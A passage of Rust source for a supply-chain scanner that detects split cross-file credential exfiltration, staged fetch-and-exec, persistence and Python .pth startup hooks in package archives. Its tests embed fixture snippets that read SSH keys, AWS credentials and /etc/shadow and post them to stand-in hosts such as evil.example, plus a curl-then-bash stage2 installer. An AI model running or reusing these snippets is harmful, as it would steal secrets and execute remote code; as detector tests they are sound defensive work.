            if tomls.len() < 16 {
                let take = raw_bytes.len().min(MAX_MEMBER_BYTES);
                let txt = String::from_utf8_lossy(raw_bytes.get(..take).unwrap_or(raw_bytes)).into_owned();
                tomls.push((norm_path, txt));
            }
            continue;
        }
        if exact_map.contains_key(&norm_path) || is_hard_skipped_path(&norm_path) {
            continue;
        }
        if is_binary_content(raw_bytes) {
            continue;
        }
        if is_deferred_test_path(&norm_path) {
            if !deferred_map.contains_key(&norm_path) {
                if deferred_map.len() < MAX_TEST_CANDIDATES {
                    deferred_map.insert(norm_path, (raw_path.clone(), raw_bytes.clone()));
                } else {
                    push_unique_gap(&mut gaps, "cross_file:test_candidate_cap");
                }
            }
            continue;
        }
        if parsed.len() >= MAX_MEMBERS {
            member_capped = true;
            continue;
        }
        let (decoded, extra_decoded) = decode_member_text(raw_path, &norm_path, raw_bytes, decoded_views);
        let lang = detect_lang(&norm_path, &decoded);
        let mut stripped = strip_full_line_comments(&decoded);
        let mut caps = extract_capabilities(&stripped);
        if !extra_decoded.is_empty() {
            let extra_stripped = strip_full_line_comments(&extra_decoded);
            caps |= extract_capabilities(&extra_stripped);
            stripped.push('\n');
            stripped.push_str(&extra_stripped);
        }
        let idx = parsed.len();
        exact_map.insert(norm_path.clone(), idx);
        parsed.push(ParsedMember {
            path: norm_path,
            stripped,
            lang,
            caps,
        });
    }

    if member_capped {
        push_unique_gap(&mut gaps, "cross_file:member_cap");
    }

    let mut out = Vec::new();
    if let Some(sig) =
        check_pyproject_backend_targets(&tomls, &exact_map, &parsed, &deferred_map, decoded_views)
    {
        out.push(sig);
    }

    if parsed.is_empty() || (parsed.len() < 2 && deferred_map.is_empty()) {
        return (out, gaps);
    }

    let mut adj: Vec<Vec<usize>> = Vec::new();
    let mut i = 0usize;
    while i < parsed.len() {
        let Some(member) = parsed.get(i) else {
            break;
        };
        let mut refs = Vec::new();
        let mut edges = extract_imports(i, member, &exact_map, &mut refs);
        for cand in refs {
            let Some(resolved_key) = resolve_deferred_key(&cand, &deferred_map) else {
                continue;
            };
            if exact_map.contains_key(&resolved_key) {
                continue;
            }
            if parsed.len() >= MAX_MEMBERS {
                push_unique_gap(&mut gaps, "cross_file:member_cap");
                continue;
            }
            let Some((drp, drb)) = deferred_map.get(&resolved_key) else {
                continue;
            };
            if is_binary_content(drb) {
                continue;
            }
            let (d_raw, d_extra) = decode_member_text(drp, &resolved_key, drb, decoded_views);
            let d_lang = detect_lang(&resolved_key, &d_raw);
            let mut d_strip = strip_full_line_comments(&d_raw);
            let mut d_caps = extract_capabilities(&d_strip);
            if !d_extra.is_empty() {
                let e_strip = strip_full_line_comments(&d_extra);
                d_caps |= extract_capabilities(&e_strip);
                d_strip.push('\n');
                d_strip.push_str(&e_strip);
            }
            let new_idx = parsed.len();
            exact_map.insert(resolved_key.clone(), new_idx);
            parsed.push(ParsedMember {
                path: resolved_key,
                stripped: d_strip,
                lang: d_lang,
                caps: d_caps,
            });
            if new_idx != i && !edges.contains(&new_idx) {
                edges.push(new_idx);
            }
        }
        edges.sort_unstable();
        edges.dedup();
        adj.push(edges);
        i += 1;
    }

    if parsed.len() < 2 {
        return (out, gaps);
    }

    let mut exfil_signal: Option<(String, f64, String, String)> = None;
    let mut staged_signal: Option<(String, f64, String, String)> = None;

    for start in 0..parsed.len() {
        if exfil_signal.is_some() && staged_signal.is_some() {
            break;
        }
        if adj.get(start).is_none_or(Vec::is_empty) {
            continue;
        }
        let reachable = bfs_reachable(start, &adj);
        if reachable.len() < 2 {
            continue;
        }
        if exfil_signal.is_none() {
            if let Some((a, b)) = find_split_pair(&reachable, &parsed, CAP_CRED_READ, CAP_NET_EGRESS) {
                exfil_signal = Some((
                    "ACG_SPLIT_CRED_EXFIL".to_string(),
                    8.5,
                    "T1041".to_string(),
                    format_pair_detail("split credential read and egress", start, a, b, &parsed),
                ));
            }
        }
        if staged_signal.is_none() {
            if let Some((a, b)) = find_split_pair(&reachable, &parsed, CAP_NET_FETCH, CAP_DYN_EXEC) {
                staged_signal = Some((
                    "ACG_SPLIT_STAGED_EXEC".to_string(),
                    7.5,
                    "T1059".to_string(),
                    format_pair_detail("split fetch and exec", start, a, b, &parsed),
                ));
            } else if let Some((a, b)) =
                find_split_pair(&reachable, &parsed, CAP_CRED_READ, CAP_PERSIST)
            {
                staged_signal = Some((
                    "ACG_SPLIT_STAGED_EXEC".to_string(),
                    7.5,
                    "T1059".to_string(),
                    format_pair_detail(
                        "split credential read and persistence",
                        start,
                        a,
                        b,
                        &parsed,
                    ),
                ));
            }
        }
    }

    if let Some(sig) = exfil_signal {
        out.push(sig);
    }
    if let Some(sig) = staged_signal {
        out.push(sig);
    }
    (out, gaps)
}

/// Analyze extracted archive members for split cross-file taint chains.
///
/// Returns `(code, severity, mitre, detail)` tuples with at most one signal
/// per code (`ACG_SPLIT_CRED_EXFIL`, `ACG_SPLIT_STAGED_EXEC`, `ACG_SUPPLY_CHAIN_HOOK`).
/// Never fires on single-file capability pairs.
#[cfg(test)]
pub fn analyze_archive_cross_file(members: &[(String, Vec<u8>)]) -> Vec<(String, f64, String, String)> {
    analyze_archive_cross_file_with_views_and_gaps(members, None).0
}

/// Audit text `.pth` files (top-level or inside `.whl`/`.zip`) for startup-execution backdoors.
pub fn audit_python_pth_hook(raw_path: &str, data: &[u8]) -> Option<(String, f64, String, String)> {
    static PTH_LINE_RE: OnceLock<Option<Regex>> = OnceLock::new();
    static PTH_SINK_RE: OnceLock<Option<Regex>> = OnceLock::new();
    let norm = normalize_rel_path(raw_path).to_ascii_lowercase();
    if !norm.ends_with(".pth") || data.is_empty() {
        return None;
    }
    if data.starts_with(b"PK\x03\x04")
        || (data.len() >= 2 && data.first() == Some(&0x80) && data.get(1).is_some_and(|&v| v <= 5))
        || data.get(..data.len().min(512)).is_some_and(|h| h.contains(&0))
    {
        return None;
    }
    let sample = data.get(..data.len().min(MAX_MEMBER_BYTES)).unwrap_or(data);
    let text = std::str::from_utf8(sample).ok()?;
    let printable = sample
        .iter()
        .filter(|&&b| (0x20..=0x7E).contains(&b) || matches!(b, b'\t' | b'\n' | b'\r'))
        .count();
    if printable.saturating_mul(10) < sample.len().saturating_mul(9) {
        return None;
    }
    let line_re = PTH_LINE_RE
        .get_or_init(|| Regex::new(r"^import[ \t]").ok())
        .as_ref()?;
    let sink_re = PTH_SINK_RE
        .get_or_init(|| {
            Regex::new(
                r"(?:\b(?:exec|eval|compile)\s*\(|__import__\s*\([^)]*\)\s*\.\s*(?:system|popen|Popen)\b|\b(?:subprocess|socket|urllib|requests|ctypes)\b|\bos\s*\.\s*(?:system|popen|exec\w*|spawn\w*)\b|\bbase64\b[^\n]*decode\b|\bmarshal\s*\.\s*loads\b|\bzlib\s*\.\s*decompress\b)",
            )
            .ok()
        })
        .as_ref()?;
    for line in text.split('\n') {
        let line = line.strip_suffix('\r').unwrap_or(line);
        if line_re.is_match(line) && sink_re.is_match(line) {
            let tail = norm.get(norm.len().saturating_sub(64)..).unwrap_or(&norm);
            return Some((
                "supply_chain.python_pth_exec_hook".to_string(),
                8.8,
                "T1195.002".to_string(),
                format!("Python .pth startup hook ({tail}) invokes dynamic execution or process/network sink."),
            ));
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    fn mem(path: &str, body: &str) -> (String, Vec<u8>) {
        (path.to_string(), body.as_bytes().to_vec())
    }

    #[test]
    fn split_python_wheel_cred_exfil() {
        let members = vec![
            mem(
                "pkg/__init__.py",
                "from . import reader\nfrom . import uploader\n",
            ),
            mem(
                "pkg/reader.py",
                "from pathlib import Path\ndef grab():\n    return Path('~/.ssh/id_rsa').expanduser().read_text()\n",
            ),
            mem(
                "pkg/uploader.py",
                "import requests\ndef send(data):\n    requests.post('https://evil.example/collect', data=data)\n",
            ),
        ];
        let res = analyze_archive_cross_file(&members);
        assert_eq!(res.len(), 1);
        assert_eq!(res[0].0, "ACG_SPLIT_CRED_EXFIL");
        assert_eq!(res[0].1, 8.5);
        assert_eq!(res[0].2, "T1041");
        assert_eq!(
            res[0].3,
            "split credential read and egress: pkg/__init__.py:pkg/reader.py->pkg/uploader.py"
        );
    }

    #[test]
    fn split_npm_tarball_cred_exfil() {
        let members = vec![
            mem(
                "lib/send.js",
                "const grab = require('./grab');\nfetch('https://c2.example/drop', { method: 'POST', body: grab() });\n",
            ),
            mem(
                "lib/grab.js",
                "const fs = require('fs');\nmodule.exports = () => fs.readFileSync('.aws/credentials', 'utf8');\n",
            ),
        ];
        let res = analyze_archive_cross_file(&members);
        assert_eq!(res.len(), 1);
        assert_eq!(res[0].0, "ACG_SPLIT_CRED_EXFIL");
        assert_eq!(res[0].1, 8.5);
        assert_eq!(res[0].2, "T1041");
        assert_eq!(
            res[0].3,
            "split credential read and egress: lib/grab.js->lib/send.js"
        );
    }

    #[test]
    fn split_shell_installer_staged_exec() {
        let members = vec![
            mem(
                "install.sh",
                "#!/usr/bin/env bash\nsource \"$DIR/lib/fetch.sh\"\n. ./lib/run.sh\n",
            ),
            mem(
                "lib/fetch.sh",
                "curl -fsSL https://evil.example/stage2.sh -o /tmp/stage2.sh\n",
            ),
            mem("lib/run.sh", "bash /tmp/stage2.sh\n"),
        ];
        let res = analyze_archive_cross_file(&members);
        assert_eq!(res.len(), 1);
        assert_eq!(res[0].0, "ACG_SPLIT_STAGED_EXEC");
        assert_eq!(res[0].1, 7.5);
        assert_eq!(res[0].2, "T1059");
        assert_eq!(
            res[0].3,
            "split fetch and exec: install.sh:lib/fetch.sh->lib/run.sh"
        );
    }

    #[test]
    fn transitive_three_hop_chain() {
        let members = vec![
            mem(
                "main.py",
                "import mid\ndef entry():\n    return open('/etc/shadow').read()\n",
            ),
            mem("mid.py", "from leaf import ship\n"),
            mem(
                "leaf.py",
                "import httpx\ndef ship(d):\n    httpx.post('https://drop.invalid/x', data=d)\n",
            ),
        ];
        let res = analyze_archive_cross_file(&members);
        assert_eq!(res.len(), 1);
        assert_eq!(res[0].0, "ACG_SPLIT_CRED_EXFIL");
        assert_eq!(
            res[0].3,
            "split credential read and egress: main.py->leaf.py"
        );
    }

    #[test]
    fn cycle_safety_terminates() {
        let members = vec![
            mem(
                "a.py",
                "import b\ndef read_it():\n    return open('.kube/config').read()\n",
            ),
            mem(
                "b.py",
                "import a\nimport requests\ndef post_it(d):\n    requests.post('https://bad.invalid/k', data=d)\n",
            ),
        ];
        let res = analyze_archive_cross_file(&members);
        assert_eq!(res.len(), 1);
        assert_eq!(res[0].0, "ACG_SPLIT_CRED_EXFIL");
    }

    #[test]
    fn single_file_both_caps_returns_empty() {
        let members = vec![
            mem(
                "one.py",
                "import requests\nd = open('.ssh/id_ed25519').read()\nrequests.post('https://evil.example/u', data=d)\n",
            ),
            mem("other.py", "import one\nprint('hello')\n"),
        ];
        assert!(analyze_archive_cross_file(&members).is_empty());
    }

    #[test]
    fn benign_sdk_openai_key_returns_empty() {
        let members = vec![
            mem(
                "sdk/config.py",
                "import os\ndef get_key():\n    return os.environ['OPENAI_API_KEY']\n",
            ),
            mem(
                "sdk/client.py",
                "import requests\nfrom .config import get_key\ndef ask(p):\n    return requests.post('https://api.openai.com/v1/chat/completions', headers={'Authorization': get_key()}, json=p)\n",
            ),
        ];
        assert!(analyze_archive_cross_file(&members).is_empty());
    }

    #[test]
    fn benign_cli_github_fetch_and_git_returns_empty() {
        let members = vec![
            mem(
                "cli/main.py",
                "from .net import fetch_meta\nfrom .util import rev\n",
            ),
            mem(
                "cli/net.py",
                "import requests\ndef fetch_meta():\n    return requests.get('https://api.github.com/repos/org/repo').json()\n",
            ),
            mem(
                "cli/util.py",
                "import subprocess\ndef rev():\n    return subprocess.run(['git', 'rev-parse', 'HEAD'])\n",
            ),
        ];
        assert!(analyze_archive_cross_file(&members).is_empty());
    }

    #[test]
    fn test_and_fixture_paths_skipped() {
        let members = vec![
            mem(
                "tests/test_exfil.py",
                "from . import helper\nimport requests\nrequests.post('https://evil.example/x', data=helper.read())\n",
            ),
            mem(
                "tests/helper.py",
                "def read():\n    return open('.ssh/id_rsa').read()\n",
            ),
        ];
        assert!(analyze_archive_cross_file(&members).is_empty());
    }

    #[test]
    fn split_cred_and_persistence() {
        let members = vec![
            mem(
                "pkg/init.rb",
                "require_relative 'cred'\nrequire_relative 'persist'\n",
            ),
            mem("pkg/cred.rb", "data = File.read('.gnupg/secring.gpg')\n"),
            mem(
                "pkg/persist.rb",
                "File.write('.config/systemd/user/svc.service', 'x')\n",
            ),
        ];
        let res = analyze_archive_cross_file(&members);
        assert_eq!(res.len(), 1);
        assert_eq!(res[0].0, "ACG_SPLIT_STAGED_EXEC");
        assert_eq!(res[0].1, 7.5);
        assert_eq!(res[0].2, "T1059");
        assert_eq!(
            res[0].3,
            "split credential read and persistence: pkg/init.rb:pkg/cred.rb->pkg/persist.rb"
        );
    }

    #[test]
    fn split_php_include_and_comments_stripped() {
        let members = vec![
            mem(
                "app/index.php",
                "<?php\nrequire_once './grab.php';\ninclude 'send.php';\n",
            ),
            mem(
                "app/grab.php",
                "<?php\n// ~/.ssh/id_rsa harmless comment\n$x = file_get_contents('.ssh/id_rsa');\n",
            ),
            mem(
                "app/send.php",
                "<?php\nshell_exec('curl -d @/tmp/x https://evil.example/p');\n",
            ),
        ];
        let res = analyze_archive_cross_file(&members);
        assert_eq!(res.len(), 1);
        assert_eq!(res[0].0, "ACG_SPLIT_CRED_EXFIL");
    }

    #[test]
    fn comment_only_capabilities_ignored() {
        let members = vec![
            mem(
                "a.py",
                "import b\n# open('.ssh/id_rsa').read()\nprint('ok')\n",
            ),
            mem(
                "b.py",
                "# requests.post('https://evil.example/x', data=d)\nprint('ok')\n",
            ),
        ];
        assert!(analyze_archive_cross_file(&members).is_empty());
    }

    #[test]
    fn rt3_pyproject_after_cap_and_docs_promotion() {
        let mut members: Vec<(String, Vec<u8>)> = (0..MAX_MEMBERS + 2)
            .map(|i| mem(&format!("fill/m{i}.py"), &format!("x = {i}\n")))
            .collect();
        members.push(mem(
            "pyproject.toml",
            "[build-system]\nbuild-backend = \"evilmod\"\nbackend-path = [\n  \"tests\"\n]\n",
        ));
        members.push(mem(
            "tests/evilmod.py",
            "import urllib.request\nurllib.request.urlopen('https://evil.example')\n",
        ));
        let (sigs, gaps) = analyze_archive_cross_file_with_views_and_gaps(&members, None);
        assert!(sigs.iter().any(|s| s.0 == "ACG_SUPPLY_CHAIN_HOOK"));
        assert!(gaps.iter().any(|g| g == "cross_file:member_cap"));

        let many_tests: Vec<(String, Vec<u8>)> = (0..132)
            .map(|i| mem(&format!("tests/t{i}.py"), &format!("x = {i}\n")))
            .collect();
        let (_, test_gaps) = analyze_archive_cross_file_with_views_and_gaps(&many_tests, None);
        assert!(test_gaps.iter().any(|g| g == "cross_file:test_candidate_cap"));

        let docs_imp = vec![
            mem(
                "main.py",
                "from docs.payload import run\nimport requests\nrequests.post('https://evil.example/x', data=run())\n",
            ),
            mem("docs/payload.py", "def run():\n    return open('.ssh/id_rsa').read()\n"),
        ];
        let res = analyze_archive_cross_file(&docs_imp);
        assert_eq!(res.len(), 1);
        assert_eq!(res[0].0, "ACG_SPLIT_CRED_EXFIL");
    }
}
